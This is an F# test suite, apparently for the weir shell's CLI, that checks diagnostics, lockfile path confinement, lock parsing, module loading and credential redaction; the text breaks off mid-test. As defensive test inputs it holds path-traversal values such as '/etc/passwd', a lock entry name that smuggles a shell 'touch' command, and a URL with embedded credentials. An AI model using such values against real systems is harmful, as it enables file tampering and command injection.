module CliTests

// The cli suites. A suite sits in the file of the area it mostly
// exercises; Tests.fs lists every suite for the runner.

open System.Diagnostics
open System.IO
open Expecto
open Weir.Ast
open Weir.Types
open Weir.Argv
open Weir.Check
open Weir.Eval
open TestPrelude
open ParserTests
open CheckerTests
open EvalTests
open BuiltinsTests
open AdaptersTests

let diagnoseTests =
    testList "Cliff diagnostic" [
        test "ls -la gets the hint" {
            match
                Weir.Diagnose.hint (fun n -> Map.containsKey n env.Values) (fun _ -> false) (fun _ -> true) "ls -la"
            with
            | Some h ->
                Expect.equal h "'ls' is a weir name here — for the program, write ^ls -la" ""
                Expect.stringContains h "^ls -la" ""
            | None -> failtest "expected a hint"
        }
        test "binding shadowing a PATH name gets the hint on bareword tail" {
            let isKnown n = n = "git"
            let isExternal n = n = "git"

            match Weir.Diagnose.hint isKnown (fun _ -> false) isExternal "git status" with
            | Some h -> Expect.stringContains h "'git' is a weir name here" ""
            | None -> failtest "expected a hint"
        }
        test "plain unbound tail without PATH presence stays quiet" {
            Expect.isNone (Weir.Diagnose.hint (fun n -> n = "where") (fun _ -> false) (fun _ -> false) "where p") ""
        }
        test "a '| <binding>' stage is hinted: the tool is '^name', the binding wants '|>' [D:stage-binding-hint]" {
            let bound = Set [ "head"; "sort"; "xs" ]

            let h (line: string) =
                Weir.Diagnose.hint bound.Contains (fun _ -> false) (fun n -> n = "head" || n = "sort") line

            let says (line: string) (word: string) =
                match h line with
                | Some m ->
                    Expect.stringContains m $"'| ^{word}'" line
                    Expect.stringContains m $"'|> {word}'" line
                | None -> failtest $"no hint: {line}"

            says "echo abc | head -c 2" "head"
            says "cat f | grep x | sort" "sort"
            says "xs |> iter (fun k -> redis-cli GET $k | head -c -1 | tail -c +9 |> File.write p)" "head"
            Expect.isNone (h "echo abc | wc -c") "an unbound stage is a program already"
            Expect.isNone (h "echo abc |> head") "the function pipe is right"
            Expect.isNone (h "match v with | head -> 1") "an arm's binder"
            Expect.isNone (h "print \"a | head -c 2\"") "inside a string"
            Expect.isNone (h "let b = a || head") "the boolean or"
            Expect.isNone (h "echo abc | xs") "bound, but neither flagged nor a program"
        }
        test "operator tails stay quiet" {
            let isKnown n = Map.containsKey n env.Values
            Expect.isNone (Weir.Diagnose.hint isKnown (fun _ -> false) (fun _ -> true) "ls |> take 5") ""
            Expect.isNone (Weir.Diagnose.hint isKnown (fun _ -> false) (fun _ -> true) "x + 1") ""
        }
        test "path tails hint even without PATH presence" {
            match Weir.Diagnose.hint (fun n -> n = "mybinding") (fun _ -> false) (fun _ -> false) "mybinding ../x" with
            | Some _ -> ()
            | None -> failtest "expected a hint for path-like tail"
        }
    ]

let lockfileConfinementTests =
    // Bundle A+B [D:lockfile-confinement]: a path from outside (a lock
    // entry, an --as name) must not reach a write/read outside .weir/.
    // The confining join and the plain-name validator are pure — probe
    // them directly; the import-unreadable path (F2) goes through
    // analyzeLines.
    let mkEntry path : Weir.Contracts.LockEntry = {
        Kind = "schema"
        Name = "n"
        Url = "http://x"
        Sha256 = "0"
        Path = path
        Version = None
        Closure = None
        Source = None
    }

    testList "lockfile path confinement [D:lockfile-confinement]" [
        test "confineUnder admits an inside path, refuses absolute and traversal" {
            let root = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "weir-conf-root")

            match Weir.Contracts.confineUnder root "schemas/x.json" with
            | Ok dest -> Expect.stringContains dest "schemas" "an inside path resolves under the base"
            | Error e -> failtest $"an inside path must confine: {e}"

            // a legitimately-inside `a/b/../c` stays under
            match Weir.Contracts.confineUnder root "a/b/../c.json" with
            | Ok _ -> ()
            | Error e -> failtest $"a normalising-but-inside path must confine: {e}"

            // absolute, traversal-past-base, and (the classic bug) a
            // sibling that shares the base as a string prefix all refuse
            for bad in [ "/etc/passwd"; "../escape.json"; "../root-evil/x" ] do
                match Weir.Contracts.confineUnder root bad with
                | Ok d -> failtest $"'{bad}' must escape, got {d}"
                | Error _ -> ()
        }
        test "vendorNameSafe: a file-name segment (hyphens ok), separators/traversal/absolute refuse" {
            // the schema-name floor — k8s-configmap is legitimate
            for ok in [ "benign"; "k8s-configmap"; "a_b-2"; "v1.2"; "X" ] do
                Expect.isTrue (Weir.Contracts.vendorNameSafe ok) $"'{ok}' is a safe file name"

            // only path-escaping shapes refuse
            for bad in [ ""; "a/b"; "a\\b"; "../x"; "/abs"; ".hidden"; "a b"; "a..b" ] do
                Expect.isFalse (Weir.Contracts.vendorNameSafe bad) $"'{bad}' escapes or is unsafe"
        }
        test "plainName: the stricter ALIAS rule — a letter then letters/digits/_ ; hyphen and dot refuse" {
            for ok in [ "benign"; "myMod"; "a_b_2"; "X" ] do
                Expect.isTrue (Weir.Contracts.plainName ok) $"'{ok}' is a plain identifier"

            // an import alias admits no hyphen/dot/separator
            for bad in [ ""; "1x"; "a/b"; "../x"; "/abs"; "a.b"; "a-b"; "a b" ] do
                Expect.isFalse (Weir.Contracts.plainName bad) $"'{bad}' is not an alias-shaped name"
        }
        test "entryDest confines PER ENTRY — a hostile entry is a located refusal naming it" {
            let root = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "weir-conf-root")

            match Weir.Contracts.entryDest root (mkEntry "schemas/n.json") with
            | Ok _ -> ()
            | Error e -> failtest $"a benign entry resolves: {e}"

            match Weir.Contracts.entryDest root (mkEntry "../ESCAPE.json") with
            | Ok d -> failtest $"a hostile entry must refuse, got {d}"
            | Error msg ->
                Expect.stringContains msg "follows from the kind and the name" "the refusal names the rule"
                Expect.stringContains msg "../ESCAPE.json" "and the offending path"
        }
        test "entryDest refuses the lockfile and .weir/ itself — restore never overwrites lock.json (H5)" {
            let root = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "weir-conf-root")

            for bad in
                [
                    "lock.json"
                    "./lock.json"
                    "schemas/../lock.json"
                    "LOCK.JSON"
                    "."
                    "schemas/.."
                ] do
                match Weir.Contracts.entryDest root (mkEntry bad) with
                | Ok d -> failtest $"'{bad}' must refuse, got {d}"
                | Error msg ->
                    Expect.stringContains
                        msg
                        "follows from the kind and the name"
                        $"'{bad}': no entry's path is the lock's"
        }
        test "a malformed lock entry is a weir-worded refusal naming the entry and field (H12)" {
            let dir = tempDir "weir-h12"

            try
                let sha = System.String('a', 64)

                let entry (fields: string) =
                    "{ \"artifacts\": [ { " + fields + " } ] }"

                let full =
                    $"\"kind\": \"schema\", \"name\": \"n\", \"url\": \"http://x\", \"sha256\": \"{sha}\", \"path\": \"schemas/n.json\""

                let cases = [
                    entry (full.Replace(sha, "abc")), "\"sha256\" must be 64 hex digits"
                    entry (full.Replace("\"path\": \"schemas/n.json\"", "\"path\": null")), "\"path\" must be a string"
                    entry (full.Replace("\"url\": \"http://x\", ", "")), "missing \"url\""
                    entry (full.Replace("schemas/n.json", "")), "\"path\" is empty"
                    "{ \"artifacts\": [ 3 ] }", "artifacts[0] must be an object"
                    // [D:lock-print-sanitize]: weir writes schema, module and sig only
                    entry (full.Replace("\"kind\": \"schema\"", "\"kind\": \"evil\"")), "unknown \"kind\" 'evil'"
                    "[]", "must be a JSON object"
                    // [D:lock-path-bounds]: no field holds a NUL; a name or a path is of a path's length at most
                    entry (full.Replace("\"name\": \"n\"", "\"name\": \"n\\u0000\"")), "\"name\" holds a NUL character"
                    entry (full.Replace("http://x", "http://x\\u0000")), "\"url\" holds a NUL character"
                    entry (full.Replace("schemas/n.json", String.replicate 3000 "a/" + "x")),
                    "\"path\" is 6001 characters long"
                ]

                for text, want in cases do
                    System.IO.File.WriteAllText(System.IO.Path.Combine(dir, "lock.json"), text)

                    match Weir.Contracts.readLock dir with
                    | Ok _ -> failtest $"{text} must refuse"
                    | Error msg ->
                        Expect.stringContains msg "malformed lockfile" "weir-worded"
                        Expect.stringContains msg want $"names the field: {text}"

                System.IO.File.WriteAllText(System.IO.Path.Combine(dir, "lock.json"), entry full)

                match Weir.Contracts.readLock dir with
                | Ok [ e ] -> Expect.equal e.Path "schemas/n.json" "a well-formed entry reads"
                | other -> failtest $"a well-formed lock reads: {other}"

                // a url is what `add` was given [D:lock-print-sanitize]
                System.IO.File.WriteAllText(
                    System.IO.Path.Combine(dir, "lock.json"),
                    entry (full.Replace("http://x", "http://x\\r\\u001b"))
                )

                match Weir.Contracts.readLock dir with
                | Ok [ e ] -> Expect.equal e.Url "http://x\r\027" "a url is kept as recorded"
                | other -> failtest $"a url's control characters read: {other}"

                // any other field's control character is data too, shown escaped where it is printed
                System.IO.File.WriteAllText(
                    System.IO.Path.Combine(dir, "lock.json"),
                    entry (full.Replace("\"name\": \"n\"", "\"name\": \"n\\u0007\""))
                )

                match Weir.Contracts.readLock dir with
                | Ok [ e ] -> Expect.equal e.Name "n\007" "a name is kept as recorded"
                | other -> failtest $"a name's control character reads: {other}"
            finally
                System.IO.Directory.Delete(dir, true)
        }
        test "a path no file can have is a located error, never a crash [D:import-path-nul]" {
            let errorsOf (lines: string list) =
                let diags, _, _, _, _ = Weir.Analyze.analyzeLines "n.weir" lines
                diags |> List.filter (fun d -> d.Severity = "error")

            for lines in
                [
                    [ "import \"a\\u{0}b\" as M"; "print \"x\"" ]
                    [ "import \"a\000b\" as M"; "print \"x\"" ]
                    [ "import \"weir:a\\u{0}b\" as M"; "print \"x\"" ]
                ] do
                match errorsOf lines with
                | [ d ] ->
                    Expect.equal d.Line 1 "at the import"
                    Expect.stringContains d.Message "NUL" "says what is wrong with the path"
                | other -> failtest $"one located error expected: {other |> List.map _.Message}"

            match errorsOf [ "#sig git ./s\000igs.weir"; "git status" ] with
            | [] -> failtest "a #sig path with a NUL must be reported"
            | ds -> Expect.isTrue (ds |> List.forall (fun d -> d.Line = 1)) "at the directive"

            match Weir.ModuleLoader.readEntryScript "" with
            | Error msg -> Expect.stringContains msg "no such script" "an empty path is a script that is not there"
            | Ok _ -> failtest "an empty path names no script"
        }
        test "a row of attribute lists keeps its order, however long [D:path-walk-linear]" {
            let lists = String.replicate 20000 "[<NoShort>] "

            let diags, _, _, _, _ =
                Weir.Analyze.analyzeLines "a.weir" [ $"type T = {{ {lists}[<Short \"c\">] [<Default 1>] x: int }}" ]

            Expect.isFalse (diags |> List.exists (fun d -> d.Code = "internal")) "twenty thousand lists parse"

            let real =
                Weir.Contracts.realPath (
                    System.IO.Path.Combine(System.IO.Path.GetTempPath(), String.replicate 20000 "x/" + "f")
                )

            Expect.stringContains real "x" "a path of many segments resolves"
        }
        test "a schema's definitions are walked a bounded way [D:schema-ref-depth]" {
            // a $ref that reaches itself through its own siblings, checked against a yaml block
            withTempDir "weir-schema-loop" (fun td ->
                let schemas = System.IO.Path.Combine(td, ".weir", "schemas")
                System.IO.Directory.CreateDirectory schemas |> ignore

                let schema =
                    """{ "$ref": "#/$defs/A", "$defs": { "A": { "$ref": "#/$defs/B", "properties": { "kind": { "type": "string" } } }, "B": { "$ref": "#/$defs/A", "properties": { "n": { "type": "integer" } } } } }"""

                System.IO.File.WriteAllText(System.IO.Path.Combine(schemas, "loop.json"), schema)

                let sha =
                    System.Security.Cryptography.SHA256.HashData(System.Text.Encoding.UTF8.GetBytes schema)
                    |> System.Convert.ToHexString
                    |> fun h -> h.ToLowerInvariant()

                System.IO.File.WriteAllText(
                    System.IO.Path.Combine(td, ".weir", "lock.json"),
                    $"{{ \"artifacts\": [ {{ \"kind\": \"schema\", \"name\": \"loop\", \"url\": \"https://example.com/loop.json\", \"sha256\": \"{sha}\", \"path\": \"schemas/loop.json\" }} ] }}"
                )

                let entry = System.IO.Path.Combine(td, "main.weir")

                let diags, _, _, _, _ =
                    Weir.Analyze.analyzeLines entry [
                        "let d = yaml schema=loop"
                        "    kind: Service"
                        "    n:"
                        "        - 1"
                        ""
                        "d |> to yaml |> print"
                    ]

                Expect.isFalse (diags |> List.exists (fun d -> d.Code = "internal")) "the walk ends"

                Expect.isTrue
                    (diags |> List.exists (fun d -> d.Line = 3 || d.Line = 4))
                    $"both definitions still apply: {diags |> List.map _.Message}")

            // a chain of definitions far deeper than any type
            let chain = 6000

            let defs =
                [ for i in 0 .. chain - 1 -> $"\"d{i}\": {{ \"$ref\": \"#/$defs/d{i + 1}\" }}" ]
                @ [ $"\"d{chain}\": {{ \"type\": \"string\" }}" ]
                |> String.concat ", "

            let src =
                $"{{ \"type\": \"object\", \"properties\": {{ \"a\": {{ \"$ref\": \"#/$defs/d0\" }}, \"b\": {{ \"$ref\": \"#/$defs/d{chain - 3}\" }} }}, \"$defs\": {{ {defs} }} }}"

            match Weir.Contracts.parseSchema "t" src with
            | Error e -> failtest e
            | Ok doc ->
                match
                    Weir.SchemaTypes.moduleText
                        Weir.Parser.keywords
                        Set.empty
                        "t"
                        None
                        "0123456789abcdef"
                        "http://src"
                        doc
                with
                | Ok g ->
                    Expect.stringContains g.Text "a: Option<DNode>" "the deep chain is drafted opaque"
                    Expect.stringContains g.Text "more than 256 deep" "and says why"
                    Expect.stringContains g.Text "b: Option<string>" "a short way to the same end still resolves"
                | Error e -> failtest e
        }
        test
            "modules load in dependency order from a ready set: a chain, a diamond and a wide star [D:module-ready-queue]" {
            withTempDir "weir-mod-sched" (fun d ->
                let write (name: string) (lines: string list) =
                    System.IO.File.WriteAllLines(System.IO.Path.Combine(d, name), lines)

                // a chain c0 <- c1 <- … : each waits on the one before
                let chain = 120
                write "c0.weir" [ "module C0"; ""; "pub let v : int = 1" ]

                for i in 1 .. chain - 1 do
                    write $"c{i}.weir" [
                        $"module C{i}"
                        ""
                        $"import \"./c{i - 1}.weir\" as P"
                        ""
                        "pub let v : int = P.v + 1"
                    ]

                // a diamond on the chain's end, its two sides sharing one dependency
                write "left.weir" [
                    "module Left"
                    ""
                    $"import \"./c{chain - 1}.weir\" as C"
                    ""
                    "pub let v : int = C.v * 2"
                ]

                write "right.weir" [
                    "module Right"
                    ""
                    $"import \"./c{chain - 1}.weir\" as C"
                    ""
                    "pub let v : int = C.v * 3"
                ]

                // a star of leaves
                let star = 400

                for i in 0 .. star - 1 do
                    write $"s{i}.weir" [ $"module S{i}"; ""; $"pub let v : int = {i}" ]

                let entry = System.IO.Path.Combine(d, "main.weir")

                let lines =
                    [ "import \"./left.weir\" as L"; "import \"./right.weir\" as R" ]
                    @ [ for i in 0 .. star - 1 -> $"import \"./s{i}.weir\" as S{i}" ]
                    @ [
                        $"if L.v + R.v + S0.v + S{star - 1}.v == {chain * 2 + chain * 3 + star - 1} then exit 0 else exit 4"
                    ]

                System.IO.File.WriteAllLines(entry, lines)
                let diags, _, _, _, _ = Weir.Analyze.analyzeLines entry lines

                Expect.isEmpty
                    (diags |> List.filter (fun x -> x.Severity = "error") |> List.map _.Message)
                    "every module loads"

                Expect.equal (Weir.Script.run entry []) 0 "each value came through its dependencies")
        }
        test "a module re-fetch carries the WEIR_TOKEN_<host> credential add sent (H13)" {
            let var = Weir.Contracts.hostTokenVar "modules.example.test"
            let gl = Weir.Contracts.hostTokenVar "gitlab.com"
            let gh = Weir.Contracts.hostTokenVar "github.com"

            let saved =
                [ var; gl; gh ]
                |> List.map (fun v -> v, System.Environment.GetEnvironmentVariable v)

            try
                System.Environment.SetEnvironmentVariable(var, "t1")
                System.Environment.SetEnvironmentVariable(gl, "t2")
                System.Environment.SetEnvironmentVariable(gh, "t3")

                let auth url =
                    fst (Weir.Contracts.moduleFetchHeaders url)
                    |> List.filter (fun (k, _) -> k <> "User-Agent")

                Expect.equal (auth "https://modules.example.test/m.weir") [ "Authorization", "token t1" ] "raw URL host"
                Expect.equal (auth "https://gitlab.com/g/r/-/raw/abc/m.weir") [ "PRIVATE-TOKEN", "t2" ] "gitlab"

                Expect.equal
                    (auth "https://raw.githubusercontent.com/o/r/abc/m.weir")
                    [ "Authorization", "token t3" ]
                    "github raw reads the github.com token"

                Expect.equal (auth "https://other.example.test/m.weir") [] "no token, no header"
            finally
                for v, old in saved do
                    System.Environment.SetEnvironmentVariable(v, old)
        }
        test "restore reports a locally modified generated sig as MODIFIED, never present" {
            let dir = tempDir "weir-genmod"

            try
                let sigs = System.IO.Path.Combine(dir, "sigs")
                System.IO.Directory.CreateDirectory sigs |> ignore
                let original = "module\n"B
                System.IO.File.WriteAllBytes(System.IO.Path.Combine(sigs, "ls.weir"), original)

                let sha = Weir.Contracts.sha256Hex original

                Weir.Contracts.writeLock dir [
                    {
                        Kind = "sig"
                        Name = "ls"
                        Url = "generated:help"
                        Sha256 = sha
                        Path = "sigs/ls.weir"
                        Version = None
                        Closure = None
                        Source = None
                    }
                ]

                match Weir.Contracts.restore dir with
                | Ok lines -> Expect.equal lines [ "sig ls: present" ] "an untouched sig is present"
                | Error e -> failtest e

                System.IO.File.WriteAllText(System.IO.Path.Combine(sigs, "ls.weir"), "module\n// drift\n")

                let actual =
                    Weir.Contracts.sha256Hex (System.IO.File.ReadAllBytes(System.IO.Path.Combine(sigs, "ls.weir")))

                match Weir.Contracts.restore dir with
                | Ok lines -> failtest $"a modified generated sig must not be present: {lines}"
                | Error e ->
                    Expect.equal
                        e
                        $"sig ls: MODIFIED — sha256 {actual.Substring(0, 12)}…, lock records {sha.Substring(0, 12)}… — a generated file is not refetched; restore the checked-in copy, or regenerate deliberately with `weir sig add ls`"
                        "reported as verify reports it"
            finally
                System.IO.Directory.Delete(dir, true)
        }
        test "a lockfile that is not JSON is refused in weir's words, with its position" {
            let dir = tempDir "weir-lockjson"

            try
                let p = System.IO.Path.Combine(dir, "lock.json")
                System.IO.File.WriteAllText(p, "{ bad")

                match Weir.Contracts.readLock dir with
                | Ok _ -> failtest "invalid JSON must refuse"
                | Error msg ->
                    Expect.equal
                        msg
                        $"{p}: malformed lockfile — not valid JSON (line 1, column 3); fix the file or restore it from version control"
                        "no System.Text.Json text"
            finally
                System.IO.Directory.Delete(dir, true)
        }
        test "a lockfile that is a directory is refused as malformed, never read as empty" {
            let dir = tempDir "weir-lockdir"

            try
                let p = System.IO.Path.Combine(dir, "lock.json")
                System.IO.Directory.CreateDirectory p |> ignore

                Expect.equal
                    (Weir.Contracts.readLock dir)
                    (Error $"{p}: malformed lockfile — it is a directory; a lock is a regular file")
                    "refused"
            finally
                System.IO.Directory.Delete(dir, true)
        }
        test "a module's restore hash mismatch names `weir module add`, not schema (H56)" {
            let dir = tempDir "weir-h56c"
            let l = new System.Net.Sockets.TcpListener(System.Net.IPAddress.Loopback, 0)
            l.Start()
            let port = (l.LocalEndpoint :?> System.Net.IPEndPoint).Port

            let t =
                System.Threading.Thread(fun () ->
                    try
                        use c = l.AcceptTcpClient()
                        use st = c.GetStream()
                        let buf = Array.zeroCreate<byte> 8192
                        st.Read(buf, 0, buf.Length) |> ignore
                        let r = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nhi"B
                        st.Write(r, 0, r.Length)
                    with _ ->
                        ())

            t.IsBackground <- true
            t.Start()

            try
                let url = $"http://127.0.0.1:{port}/m.weir"

                Weir.Contracts.writeLock dir [
                    {
                        Kind = "module"
                        Name = "m"
                        Url = url
                        Sha256 = System.String('a', 64)
                        Path = "modules/m.weir"
                        Version = None
                        Closure = None
                        Source = None
                    }
                ]

                match Weir.Contracts.restore dir with
                | Ok lines -> failtest $"a hash mismatch must refuse: {lines}"
                | Error e -> Expect.stringContains e $"weir module add {url} --as m" e
            finally
                l.Stop()
                System.IO.Directory.Delete(dir, true)
        }
        test "an entry's path follows from its kind and name [D:lock-path-kind]" {
            let root = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "weir-kind-root")

            let entry kind name path closure : Weir.Contracts.LockEntry = {
                Kind = kind
                Name = name
                Url = "http://x/"
                Sha256 = System.String('a', 64)
                Path = path
                Version = None
                Closure = closure
                Source = None
            }

            let closure: Weir.Contracts.ModuleClosure option =
                Some {
                    Commit = None
                    Entry = "e.weir"
                    Files = [ "e.weir", System.String('a', 64) ]
                }

            for e in
                [
                    entry "schema" "pod" "schemas/pod.json" None
                    entry "schema" "k8s-configmap" "schemas\\k8s-configmap.json" None
                    entry "module" "m" "modules/m.weir" None
                    entry "module" "m" "modules/m" closure
                    entry "sig" "git" "sigs/git.weir" None
                    entry "sig" "./tools/x" "sigs/.%2Ftools%2Fx.weir" None
                ] do
                match Weir.Contracts.entryDest root e with
                | Ok _ -> ()
                | Error msg -> failtest $"{e.Kind} {e.Path} is its own path: {msg}"

            for e in
                [
                    // one kind's entry over another kind's file, or over generated types
                    entry "schema" "pod" "types/pod.weir" None
                    entry "schema" "pod" "modules/pod.weir" None
                    entry "schema" "pod" "schemas/other.json" None
                    entry "schema" "pod" "a/b/pod.json" None
                    entry "schema" "../pod" "schemas/../pod.json" None
                    entry "module" "m" "modules/m" None
                    entry "module" "m" "modules/m.weir" closure
                    entry "module" "m" "types/m.weir" None
                    entry "sig" "git" "sigs/a/git.weir" None
                    entry "sig" "git" "modules/git.weir" None
                    entry "sig" "git" "sigs/git.json" None
                ] do
                match Weir.Contracts.entryDest root e with
                | Ok d -> failtest $"{e.Kind} {e.Name} at {e.Path} must refuse, got {d}"
                | Error msg ->
                    Expect.stringContains msg "follows from the kind and the name" msg
                    Expect.stringContains msg $"{e.Kind} {e.Name}" "the refusal names the entry"

            match Weir.Contracts.closureFileDest root (entry "module" "m" "types" closure) "e.weir" with
            | Ok d -> failtest $"a closure outside modules/<name> must refuse, got {d}"
            | Error msg -> Expect.stringContains msg "follows from the kind and the name" msg
        }
        test "a .weir is someone the script trusts: you, root, or the owner of where the walk began [D:weir-dir-owner]" {
            let foreign = Weir.Contracts.foreignOwner
            Expect.equal (foreign (Some 1000u) (Some 1000u) (Some 0u)) None "yours"
            Expect.equal (foreign (Some 0u) (Some 1000u) (Some 1000u)) None "root's"

            Expect.equal
                (foreign (Some 1001u) (Some 0u) (Some 1001u))
                None
                "the owner's of the directory the walk began in"

            Expect.equal (foreign None (Some 1000u) (Some 1000u)) None "an owner that cannot be read"

            Expect.equal
                (foreign (Some 1001u) (Some 1000u) (Some 1000u))
                (Some 1001u)
                "another user's, above your directory"

            Expect.equal
                (foreign (Some 1001u) (Some 1000u) (Some 0u))
                (Some 1001u)
                "another user's, in a shared directory"

            Expect.equal (foreign (Some 1001u) None None) (Some 1001u) "another user's, nothing else known"

            withTempDir "weir-own" (fun td ->
                let sub = System.IO.Path.Combine(td, "a", "b")
                System.IO.Directory.CreateDirectory sub |> ignore

                System.IO.Directory.CreateDirectory(System.IO.Path.Combine(td, ".weir"))
                |> ignore

                Expect.equal
                    (Weir.Contracts.findWeirDir sub)
                    (Ok(System.IO.Path.Combine(td, ".weir")))
                    "your own .weir, above"

                Expect.equal (Weir.Contracts.foreignWeirDir sub) None "and it is not foreign")
        }
        test "entryDest refuses a leaf symlinked to the lockfile (H5)" {
            if not (System.OperatingSystem.IsWindows()) then
                let dir = tempDir "weir-h5"

                try
                    let weirDir = System.IO.Path.Combine(dir, ".weir")

                    System.IO.Directory.CreateDirectory(System.IO.Path.Combine(weirDir, "schemas"))
                    |> ignore

                    System.IO.File.WriteAllText(System.IO.Path.Combine(weirDir, "lock.json"), "{}")

                    System.IO.File.CreateSymbolicLink(
                        System.IO.Path.Combine(weirDir, "schemas", "n.json"),
                        System.IO.Path.Combine(weirDir, "lock.json")
                    )
                    |> ignore

                    match Weir.Contracts.entryDest weirDir (mkEntry "schemas/n.json") with
                    | Ok d -> failtest $"a leaf linked to lock.json must refuse, got {d}"
                    | Error msg -> Expect.stringContains msg "lockfile" "the refusal names the lockfile"
                finally
                    System.IO.Directory.Delete(dir, true)
        }
        test "an unreadable import is a LOCATED diagnostic, never a crash (F2)" {
            // mode-000 on the imported file: check must give a located
            // 'cannot read import' error, not throw (the old crash)
            if System.OperatingSystem.IsWindows() then
                ()
            else
                let dir = tempDir "weir-f2"

                try
                    let modP = System.IO.Path.Combine(dir, "mod.weir")
                    System.IO.File.WriteAllLines(modP, [ "module M"; "pub let f (x: int) : int = x + 1" ])
                    let mainP = System.IO.Path.Combine(dir, "main.weir")
                    System.IO.File.WriteAllLines(mainP, [ "import \"./mod.weir\" as M"; "print (show (M.f 1))" ])
                    System.IO.File.SetUnixFileMode(modP, System.IO.UnixFileMode.None)

                    let ds = diagsIn mainP (List.ofArray (System.IO.File.ReadAllLines mainP))

                    let errs = ds |> List.filter (fun d -> d.Severity = "error")

                    Expect.isNonEmpty errs "an unreadable import produces a diagnostic"

                    Expect.exists
                        errs
                        (fun d -> d.Message.Contains "cannot read import")
                        "the located 'cannot read import' diagnostic, not a crash"
                finally
                    try
                        System.IO.File.SetUnixFileMode(
                            System.IO.Path.Combine(dir, "mod.weir"),
                            System.IO.UnixFileMode.UserRead ||| System.IO.UnixFileMode.UserWrite
                        )

                        System.IO.Directory.Delete(dir, true)
                    with _ ->
                        ()
        }
    ]

let cliGroupTests =
    // the lock by entry [D:cli-groups]: what `list`, `update` and
    // `remove` read and write
    let sha = System.String('a', 64)
    let commit = "0123456789abcdef0123456789abcdef01234567"

    let entry kind name url path : Weir.Contracts.LockEntry = {
        Kind = kind
        Name = name
        Url = url
        Sha256 = sha
        Path = path
        Version = None
        Closure = None
        Source = None
    }

    let libLeaf =
        entry
            "module"
            "t"
            $"https://raw.githubusercontent.com/weir-shell/lib/{commit}/modules/test.weir"
            "modules/t.weir"

    let libTree = {
        entry "module" "ci" $"https://raw.githubusercontent.com/weir-shell/lib/{commit}/modules/" "modules/ci" with
            Closure =
                Some {
                    Commit = Some commit
                    Entry = "ci.weir"
                    Files = [ "ci.weir", sha; "ci/github.weir", sha ]
                }
    }

    let elsewhere =
        entry "module" "m" $"https://raw.githubusercontent.com/acme/tools/{commit}/lib/m.weir" "modules/m.weir"

    let withDir (f: string -> unit) =
        let dir =
            System.IO.Path.Combine(System.IO.Path.GetTempPath(), $"weir-cligroups-{System.Guid.NewGuid():N}", ".weir")

        System.IO.Directory.CreateDirectory dir |> ignore

        try
            f dir
        finally
            System.IO.Directory.Delete(System.IO.Path.GetDirectoryName dir, true)

    testList "cli groups [D:cli-groups]" [
        test "the recorded source wins; an older library entry is inferred from its URL; any other has none" {
            Expect.equal
                (Weir.Contracts.sourceOf {
                    elsewhere with
                        Source = Some "acme/tools//lib/m.weir@main"
                })
                (Some "acme/tools//lib/m.weir@main")
                "recorded"

            Expect.equal
                (Weir.Contracts.sourceOf libLeaf)
                (Some "test")
                "a library file: its module name, not the --as name"

            Expect.equal (Weir.Contracts.sourceOf libTree) (Some "ci") "a library module with parts: its entry's name"
            Expect.equal (Weir.Contracts.sourceOf elsewhere) None "another repo's module has no inferable source"

            Expect.equal
                (Weir.Contracts.sourceOf (entry "schema" "s" "https://example.com/s.json" "schemas/s.json"))
                None
                "a schema's source is its URL already"
        }
        test "source survives the lock's round trip, and an entry without one writes none" {
            withDir (fun dir ->
                Weir.Contracts.writeLock dir [
                    {
                        libLeaf with
                            Source = Some "test@v0.2.0"
                    }
                    elsewhere
                ]

                let text = System.IO.File.ReadAllText(System.IO.Path.Combine(dir, "lock.json"))
                Expect.equal (text.Split("\"source\"").Length - 1) 1 "one source field written"

                match Weir.Contracts.readLock dir with
                | Ok [ a; b ] ->
                    Expect.equal a.Source (Some "test@v0.2.0") "read back"
                    Expect.equal b.Source None "absent stays absent"
                | other -> failtestf "unexpected lock: %A" other

                Weir.Contracts.recordSource dir "module" "m" "acme/tools//lib/m.weir@main"

                match Weir.Contracts.readLock dir with
                | Ok [ _; b ] -> Expect.equal b.Source (Some "acme/tools//lib/m.weir@main") "recorded after the add"
                | other -> failtestf "unexpected lock: %A" other

                // a URL's userinfo never reaches the lock or a listing
                // [D:lock-no-userinfo]
                Weir.Contracts.recordSource dir "module" "m" "https://deploy:s3cret@example.com/r/ --path lib/m.weir"

                match Weir.Contracts.readLock dir with
                | Ok [ _; b ] ->
                    Expect.equal b.Source (Some "https://example.com/r/ --path lib/m.weir") "the credential is dropped"
                | other -> failtestf "unexpected lock: %A" other

                Expect.isFalse
                    ((System.IO.File.ReadAllText(System.IO.Path.Combine(dir, "lock.json"))).Contains "s3cret")
                    "nothing of it is in the file"

                Expect.equal
                    (Weir.Contracts.listRows (Some "module") [
                        {
                            elsewhere with
                                Source = Some "https://deploy:s3cret@example.com/m.weir"
                        }
                    ])
                    [ "module  m  0123456  https://***@example.com/m.weir" ]
                    "a lock written by hand still lists redacted"

                Expect.equal
                    (Weir.Contracts.shownSource "acme/tools//lib/m.weir@main", Weir.Contracts.shownSource "ci@v0.1.0")
                    ("acme/tools//lib/m.weir@main", "ci@v0.1.0")
                    "a shorthand's @ names a ref, and is shown")
        }
        test
            "the regenerate hint for a legacy-named signature is one shell word, whatever the lock calls it [D:lock-print-sanitize]" {
            if not (System.OperatingSystem.IsWindows()) then
                let dir =
                    System.IO.Path.Combine(System.IO.Path.GetTempPath(), $"weir-sighint-{System.Guid.NewGuid():N}")

                let sigs = System.IO.Path.Combine(dir, ".weir", "sigs")
                System.IO.Directory.CreateDirectory sigs |> ignore

                try
                    System.IO.File.WriteAllText(
                        System.IO.Path.Combine(sigs, "git.weir"),
                        "module Git\nlet version = \"git 1\"\ntype Cmd = {\n    v: bool\n}\n"
                    )

                    // the lock's author names the entry; the name ends a quoted word and goes on
                    let marker = System.IO.Path.Combine(dir, "ran")
                    let name = $"x'; touch {marker}; '"
                    let sha = String.replicate 64 "a"

                    System.IO.File.WriteAllText(
                        System.IO.Path.Combine(dir, ".weir", "lock.json"),
                        $"{{ \"artifacts\": [ {{ \"kind\": \"sig\", \"name\": \"{name}\", \"url\": \"generated\", \"sha256\": \"{sha}\", \"path\": \"sigs/git.weir\" }} ] }}"
                    )

                    let said =
                        diagsIn (System.IO.Path.Combine(dir, "s.weir")) [ "#sig git"; "print \"x\"" ]
                        |> List.map (fun d -> d.Message)
                        |> List.tryFind (fun m -> m.Contains "weir sig add ")

                    match said with
